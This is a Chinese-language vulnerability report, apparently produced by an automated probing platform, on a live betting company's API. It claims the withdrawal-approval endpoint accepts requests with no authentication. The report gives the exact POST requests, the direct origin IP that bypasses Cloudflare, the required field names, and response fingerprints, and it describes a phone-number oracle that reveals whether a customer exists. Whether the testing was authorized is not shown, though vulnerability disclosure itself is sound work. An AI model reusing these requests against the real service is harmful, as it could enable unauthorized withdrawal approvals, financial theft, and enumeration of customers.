# Betika api.betika.co.tz /v1/shop/approve/withdraw 零鉴权

## 0. 定性结论
- 路由：`POST /v1/shop/approve/withdraw`（仅 POST，GET 返回 404 `{"message":"Unknown route ..."}`）
- 后端：api.betika.co.tz → GCP 34.107.158.27（nginx，裸后端，不经 Cloudflare）
- 鉴权：无。不带 Authorization / apiKey 与带随机 Bearer 的响应逐字节相同。
- 语义：betika-shop 门店前端「门店替顾客发起/审批提现」的运营端点（源码
  `frontend/controllers/ShopWithdrawalsController.php:411-432`、`618-637`，
  `$url = $config['webApiUrl']."shop/approve/withdraw"`，`curlPostData`
  只设 `Content-Type: application/json` 与 `Accept-Language`，无任何鉴权头）。

## 1. 前置
1. 能直连 api.betika.co.tz（34.107.158.27）；有系统代理时必须 `--noproxy '*'`。
2. 零账号 / 零 Cookie / 零 Authorization / 零 apiKey。
3. 只发 `Content-Type: application/json` 与 `Accept-Language: en`。
4. 所有 id / msisdn / amount 均用占位值与非法值，只验证到「进入业务层」。

## 2. 三条请求（判据链）

### ① 路由存在 + 字段门（期望 422/50B）
```http
POST /v1/shop/approve/withdraw HTTP/1.1
Host: api.betika.co.tz
Content-Type: application/json
Accept-Language: en

{}
```
```
HTTP/1.1 422
{"status":422,"message":"All fields are required"}
```
md5 cda571e0c1e1（50B）。带 `Authorization: Bearer 5eBOG...` 与不带同 md5。
同批 29 条 shop/admin 语义路径（GET+POST）全部 404 `{"message":"Unknown route ..."}`，
GET 本路径亦 404 ⇒ method 级精确注册，不是通配兜底。

### ② 完整字段 → 进入用户查询业务层（关键判据）
```http
POST /v1/shop/approve/withdraw HTTP/1.1
Host: api.betika.co.tz
Content-Type: application/json
Accept-Language: en

{"withdrawal_id":999999999,"endCustomerIP":"127.0.0.1","msisdn":"251700000000","shop_profile_id":738405,"profile_id":999999999,"reference_id":"zzq9f3x1","amount":-1,"approved_by":"zzq9f3x1","source":"zzq9f3x1","language":"en"}
```
```
HTTP/1.1 422
{"status":422,"message":"User does not exist"}
```
md5 4d6cd4c95b8a（46B）。

### ③ 阴性对照：删掉 msisdn
```
HTTP/1.1 422
{"status":422,"message":"All fields are required"}
```
⇒ ② 的 46B 响应是**字段门之后的用户查询分支**，不是通用错误信封。

### ④ 鉴权头差分
同一 ② body：
- `Authorization: Bearer zzz.invalid.token` → 422 / 46B / md5 4d6cd4c95b8a
- 完全不带自定义头 → 422 / 46B / md5 4d6cd4c95b8a

两次响**逐字节相同** ⇒ 服务端不校验 token / apiKey。

## 3. 判据汇总
| 现象 | 结论 |
|---|---|
| `{}` → 422 `All fields are required`，其余 shop 路径 404 | 路由存在且只注册 POST |
| 完整字段 → 422 `User does not exist` | 已穿过字段门进入用户查询业务层 |
| 去 msisdn → 回落 `All fields are required` | 46B 是用户分支，不是通用信封 |
| 随机 Bearer 与无头响应同 md5 | 无鉴权 |

## 4. 影响
- 按源码语义，该接口用于审批/出款顾客提现；任意公网匿名请求者可对真实顾客的
  待处理提现发起审批（写操作成笔未触发，属推断）。
- 422 文案差异（`User does not exist` vs 其它）构成匿名 msisdn → 顾客存在性 oracle。

## 5. 证伪条件
- 带随机 Bearer 与不带头的响应出现分叉（401/403 或不同 md5）；
- 完整字段请求回落到 `All fields are required` 之外的通用错误、或不再出现用户查询分支。
实测两者均不成立，故「无鉴权」成立。

## 6. 记录
- 2026-11-12，/opt/artex/data/tasks/38/i9954/{tz_pass.json,approve_probe2.json,approve_probe3.json,ctl2.py,shop_paths.txt}
- python3 requests 经平台记录代理 HTTPS，限速 2.0–2.5s，只读级探针。